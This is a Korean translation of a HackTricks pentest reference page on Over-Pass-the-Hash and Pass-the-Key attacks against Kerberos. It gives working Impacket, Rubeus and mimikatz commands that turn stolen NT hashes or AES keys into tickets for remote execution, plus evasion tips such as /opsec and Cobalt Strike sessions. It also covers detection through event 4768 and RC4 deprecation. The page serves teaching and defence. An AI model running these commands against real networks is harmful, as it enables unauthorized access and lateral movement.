# <span class="translation-source-anchor" id="over-pass-the-hashpass-the-key"></span>해시 오버패스/키 패스

{{#include ../../banners/hacktricks-training.md}}


## <span class="translation-source-anchor" id="overpass-the-hashpass-the-key-ptk"></span>해시 오버패스/키 패스(PTK)

**해시 오버패스/키 패스(PTK)** 공격은 기존 NTLM 프로토콜이 제한되고 Kerberos 인증이 우선시되는 환경을 대상으로 설계되었습니다. 이 공격은 사용자의 NTLM 해시 또는 AES 키를 이용해 Kerberos 티켓을 요청함으로써 네트워크 내 리소스에 무단으로 접근합니다.

엄밀히 말하면:

- **해시 오버패스(Over-Pass-the-Hash)** 는 일반적으로 **NT 해시**를 **RC4-HMAC** Kerberos 키를 통해 Kerberos TGT로 변환하는 것을 의미합니다.
- **키 패스(Pass-the-Key)** 는 더 일반적인 방식으로, **AES128/AES256**과 같은 Kerberos 키를 이미 보유한 상태에서 그 키로 TGT를 직접 요청합니다.

보안이 강화된 환경에서는 이 차이가 중요합니다. **RC4가 비활성화**되어 있거나 KDC가 더 이상 이를 기본으로 간주하지 않는다면 **NT 해시만으로는 충분하지 않으며** , **AES 키** (또는 이를 파생할 평문 암호)가 필요합니다.

이 공격을 실행하려면 먼저 대상 사용자 계정의 NTLM 해시나 암호를 확보해야 합니다. 이 정보를 확보하면 해당 계정의 티켓 발급 티켓(TGT)을 얻어 사용자가 권한을 가진 서비스나 컴퓨터에 접근할 수 있습니다.

다음 명령으로 절차를 시작할 수 있습니다.<sup>[[1]](#references)</sup>

```bash
python getTGT.py -dc-ip 10.10.10.10 jurassic.park/velociraptor -hashes :2a3de7fe356ee524cc9f3d579f2e0aa7
export KRB5CCNAME=/root/impacket-examples/velociraptor.ccache
python psexec.py jurassic.park/velociraptor@labwws02.jurassic.park -k -no-pass
```

AES256이 필요한 경우 `-aesKey [AES key]` 옵션을 사용할 수 있습니다.<sup>[[1]](#references)</sup>

```bash
python getTGT.py -dc-ip 10.10.10.10 jurassic.park/velociraptor -aesKey <AES256_HEX>
export KRB5CCNAME=velociraptor.ccache
python wmiexec.py -k -no-pass jurassic.park/velociraptor@labwws02.jurassic.park
```

`getTGT.py`는 `-service <SPN>`를 사용해 **AS-REQ를 통해 서비스 티켓을 직접 요청하는 기능**도 지원합니다. 추가 TGS-REQ 없이 특정 SPN에 대한 티켓을 원할 때 유용합니다:

```bash
python getTGT.py -dc-ip 10.10.10.10 -aesKey <AES256_HEX> -service cifs/labwws02.jurassic.park jurassic.park/velociraptor
```

또한 획득한 티켓은 `smbexec.py`나 `wmiexec.py` 등 다양한 도구와 함께 사용할 수 있어 공격 범위를 넓힐 수 있습니다.

_PyAsn1Error_ 또는 _KDC가 이름을 찾을 수 없음_ 과 같은 문제는 대개 Impacket 라이브러리를 업데이트하거나 IP 주소 대신 호스트 이름을 사용하면 해결되어 Kerberos KDC와의 호환성을 확보할 수 있습니다.

Rubeus.exe를 사용하는 다음 대체 명령 시퀀스는 이 기법의 또 다른 측면을 보여 줍니다.<sup>[[1]](#references)</sup>

```bash
.\Rubeus.exe asktgt /domain:jurassic.park /user:velociraptor /rc4:2a3de7fe356ee524cc9f3d579f2e0aa7 /ptt
.\PsExec.exe -accepteula \\labwws02.jurassic.park cmd
```

이 방법은 티켓을 직접 확보하고 인증에 활용하는 데 초점을 둔 **키 패스(Pass the Key)** 방식과 유사합니다. 실제로는:

- `Rubeus asktgt`는 **원시 Kerberos AS-REQ/AS-REP**를 직접 전송하므로 `/luid`로 다른 로그온 세션을 대상으로 하거나 `/createnetonly`로 별도 세션을 만들려는 경우가 아니면 관리자 권한이 **필요하지 않습니다** .<sup>[[2]](#references)</sup>
- `mimikatz sekurlsa::pth`는 자격 증명 자료를 로그온 세션에 삽입하므로 **LSASS에 접근합니다**. 따라서 일반적으로 로컬 관리자 또는 `SYSTEM` 권한이 필요하며, EDR 관점에서도 더 눈에 띕니다.

Mimikatz 사용 예:

```bash
sekurlsa::pth /user:velociraptor /domain:jurassic.park /ntlm:2a3de7fe356ee524cc9f3d579f2e0aa7 /run:cmd.exe
sekurlsa::pth /user:velociraptor /domain:jurassic.park /aes256:<AES256_HEX> /run:cmd.exe
```

운영 보안을 준수하고 AES256을 사용하려면 다음 명령을 실행할 수 있습니다:

```bash
.\Rubeus.exe asktgt /user:<USERNAME> /domain:<DOMAIN> /aes256:HASH /nowrap /opsec
```

`/opsec`은 Rubeus가 생성하는 트래픽이 기본 Windows Kerberos 트래픽과 약간 다르기 때문에 관련이 있습니다. 또한 `/opsec`은 **AES256** 트래픽용입니다. RC4와 함께 사용하려면 대개 `/force`가 필요한데, 이는 **최신 도메인에서 RC4 자체가 강한 탐지 신호**라는 점에서 이 옵션의 취지를 상당 부분 무색하게 합니다.

## <span class="translation-source-anchor" id="detection-notes"></span>탐지 관련 참고 사항

모든 TGT 요청은 DC에서 **이벤트 `4768`** 을 생성합니다. 최신 Windows 빌드의 이 이벤트에는 구형 문서에서 언급한 것보다 유용한 필드가 더 많이 포함됩니다:

- `TicketEncryptionType`은 발급된 TGT에 사용된 암호화 유형을 나타냅니다. 일반적인 값은 **RC4-HMAC**의 경우 `0x17`, **AES128**의 경우 `0x11`, **AES256**의 경우 `0x12`입니다.<sup>[[3]](#references)</sup>
- 업데이트된 이벤트에는 `SessionKeyEncryptionType`, `PreAuthEncryptionType`, 클라이언트가 광고한 암호화 유형도 표시되므로, **실제 RC4 의존성**과 혼란을 일으키는 레거시 기본값을 구분하는 데 도움이 됩니다.
- 최신 환경에서 `0x17`이 보인다면 계정, 호스트 또는 KDC 대체 경로에서 여전히 RC4를 허용하고 있으며, 따라서 NT 해시 기반 Over-Pass-the-Hash에 더 취약하다는 좋은 단서입니다.

Microsoft는 2022년 11월 Kerberos 강화 업데이트 이후 기본 RC4 동작을 점진적으로 줄여 왔으며, 현재 공개된 지침은 **2026년 2분기 말까지 AD DC의 기본 암호화 유형으로 간주되는 RC4를 제거하는 것**입니다. 공격자 관점에서 이는 **AES를 사용한 Pass-the-Key**가 점점 더 신뢰할 수 있는 경로가 되는 반면, 기존의 **NT 해시 전용 OpTH**는 보안이 강화된 환경에서 계속 더 자주 실패하게 된다는 뜻입니다.<sup>[[3]](#references)</sup>

Kerberos 암호화 유형 및 관련 티켓 동작에 관한 자세한 내용은 다음을 참조하세요:

{{#ref}}
kerberos-authentication.md
{{#endref}}

## <span class="translation-source-anchor" id="stealthier-version"></span>더 은밀한 버전

> [!WARNING]
> 각 로그온 세션에는 활성 TGT가 한 번에 하나만 있을 수 있으므로 주의하세요.

1. Cobalt Strike의 **`make_token`** 을 사용해 새 로그온 세션을 만듭니다.
2. 그런 다음 Rubeus를 사용해 기존 세션에 영향을 주지 않고 새 로그온 세션용 TGT를 생성합니다.

Rubeus 자체에서도 희생용 **로그온 유형 9** 세션을 사용해 비슷하게 격리할 수 있습니다:

```bash
.\Rubeus.exe asktgt /user:<USERNAME> /domain:<DOMAIN> /aes256:<AES256_HEX> /createnetonly:C:\Windows\System32\cmd.exe /show /ptt
```

이렇게 하면 현재 세션의 TGT를 덮어쓰지 않으며, 일반적으로 티켓을 기존 로그온 세션으로 가져오는 것보다 안전합니다.

## <span class="translation-source-anchor" id="references"></span>참고 자료

- [1] [Tarlogic - Kerberos(II): Kerberos를 공격하는 방법?](https://www.tarlogic.com/blog/how-to-attack-kerberos/)
- [2] [GhostPack - Rubeus(GitHub 저장소)](https://github.com/GhostPack/Rubeus)
- [3] [Microsoft Learn - Kerberos에서 RC4 사용 감지 및 수정](https://learn.microsoft.com/en-us/windows-server/security/kerberos/detect-remediate-rc4-kerberos)

{{#include ../../banners/hacktricks-training.md}}

